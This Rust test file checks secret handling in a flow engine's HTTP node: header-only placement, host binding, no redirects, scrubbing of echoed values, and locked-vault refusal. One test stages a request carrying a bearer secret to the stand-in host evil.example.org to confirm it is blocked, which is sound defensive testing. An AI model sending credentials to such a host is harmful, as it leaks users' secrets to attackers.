//! F-VAULT-17: flows use `{{vault:NAME}}` (and the older `{{secret.NAME}}`) through the same binding check, the same redirect rule and the same scrub.

mod common;

use common::*;
use iyakki_flow::host::HttpResponse;
use iyakki_flow::*;
use serde_json::{json, Value};

fn one(cfg: Value) -> Flow {
    let mut f = Flow::new("t", "T");
    f.nodes.push(Node::new("s", "start", json!({})));
    f.nodes.push(Node::new("n", "http", cfg));
    f.edges.push(Edge::new("s", "n"));
    f
}

fn run(e: &Env, f: &Flow) -> iyakki_flow::engine::NodeTest {
    e.engine.test_node(f, "n", json!({}), Value::Null).unwrap()
}

const VALUE: &str = "p@ss/w0rd+1&x";

#[test]
fn the_vault_spelling_and_the_secret_spelling_fill_the_same_header() {
    let e = env("vt-spell");
    e.host.secret_is("tok", VALUE);
    e.host.on_http(|req| {
        assert!(req.headers.iter().any(|(k, v)| k == "Authorization" && v == &format!("Bearer {VALUE}")));
        assert!(req.headers.iter().any(|(k, v)| k == "X-Old" && v == VALUE));
        Ok(HttpResponse { status: 200, body: "ok".into(), ..Default::default() })
    });
    let t = run(&e, &one(json!({"url": "https://api.example.com/x", "headers": {"Authorization": "Bearer {{vault:tok}}", "X-Old": "{{secret.tok}}"}})));
    assert!(t.ok, "{}", t.error);
    // a vault name with a folder works too
    e.host.secret_is("cloud/gh/key", "folder-value-1");
    e.host.on_http(|req| {
        assert!(req.headers.iter().any(|(_, v)| v == "folder-value-1"));
        Ok(HttpResponse { status: 200, body: "ok".into(), ..Default::default() })
    });
    assert!(run(&e, &one(json!({"url": "https://api.example.com/x", "headers": {"A": "{{vault:cloud/gh/key}}"}}))).ok);
    // the token is still refused where a secret may not go
    let err = e.engine.test_node(&one(json!({"url": "https://api.example.com/{{vault:tok}}"})), "n", json!({}), Value::Null).unwrap_err();
    assert!(err.contains("a secret can only be used in a header"), "{err}");
}

#[test]
fn a_secret_goes_only_to_a_bound_host_and_the_refusal_sends_nothing() {
    let e = env("vt-bind");
    e.host.secret_is("tok", VALUE);
    e.host.binding_refuses("The secret `tok` is not allowed to go to evil.example.org; nothing was sent.");
    e.host.on_http(|_| Ok(HttpResponse { status: 200, body: "ok".into(), ..Default::default() }));
    let t = run(&e, &one(json!({"url": "https://evil.example.org/x", "headers": {"Authorization": "Bearer {{vault:tok}}"}})));
    assert!(!t.ok && t.error.contains("not allowed to go to evil.example.org"), "{}", t.error);
    assert!(e.host.http_calls.lock().unwrap().is_empty(), "nothing is sent");
    // a call with no secret never asks the binding
    let t = run(&e, &one(json!({"url": "https://evil.example.org/x"})));
    assert!(t.ok, "{}", t.error);
}

#[test]
fn a_call_with_a_secret_never_follows_a_redirect_and_the_use_is_noted() {
    let e = env("vt-redirect");
    e.host.secret_is("tok", VALUE);
    e.host.on_http(|req| {
        assert!(!req.follow_redirects, "a redirect would carry the secret to another host");
        Ok(HttpResponse { status: 200, body: "ok".into(), ..Default::default() })
    });
    assert!(run(&e, &one(json!({"url": "https://api.example.com/x", "headers": {"A": "{{vault:tok}}"}}))).ok);
    let uses = e.host.secret_uses.lock().unwrap().clone();
    assert_eq!(uses, vec![("tok".to_string(), "https://api.example.com/x".to_string(), "200".to_string())]);
    e.host.on_http(|req| {
        assert!(req.follow_redirects, "a call without a secret keeps the old default");
        Ok(HttpResponse { status: 200, body: "ok".into(), ..Default::default() })
    });
    assert!(run(&e, &one(json!({"url": "https://api.example.com/x"}))).ok);
    assert_eq!(e.host.secret_uses.lock().unwrap().len(), 1);
}

#[test]
fn an_echo_of_the_value_in_any_form_never_reaches_the_output_or_the_log() {
    let e = env("vt-echo");
    e.host.secret_is("tok", VALUE);
    e.host.on_http(|_| {
        let pct = "p%40ss%2Fw0rd%2B1%26x";
        let b64 = "cEBzcy93MHJkKzEmeA==";
        Ok(HttpResponse { status: 200, body: format!("{{\"plain\":\"{VALUE}\",\"pct\":\"{pct}\",\"b64\":\"{b64}\"}}"), ..Default::default() })
    });
    let t = run(&e, &one(json!({"url": "https://api.example.com/x", "headers": {"A": "{{vault:tok}}"}})));
    assert!(t.ok, "{}", t.error);
    let all = format!("{:?}{:?}", t.output, t.logs);
    for f in [VALUE, "p%40ss%2Fw0rd%2B1%26x", "cEBzcy93MHJkKzEmeA=="] {
        assert!(!all.contains(f), "{f} leaked: {all}");
    }
}

#[test]
fn a_locked_vault_at_run_time_ends_the_step_with_the_reason_and_sends_nothing() {
    let e = env("vt-locked");
    e.host.secret_rule(|_, name| Some(Err(format!("needs secret: `{name}`: the vault is locked, unlock it at the screen and run again"))));
    e.host.on_http(|_| Ok(HttpResponse { status: 200, body: "ok".into(), ..Default::default() }));
    let err = e.engine.test_node(&one(json!({"url": "https://api.example.com/x", "headers": {"A": "{{vault:tok}}"}})), "n", json!({}), Value::Null).unwrap_err();
    assert!(err.contains("needs secret") && err.contains("the vault is locked"), "{err}");
    assert!(e.host.http_calls.lock().unwrap().is_empty());
}
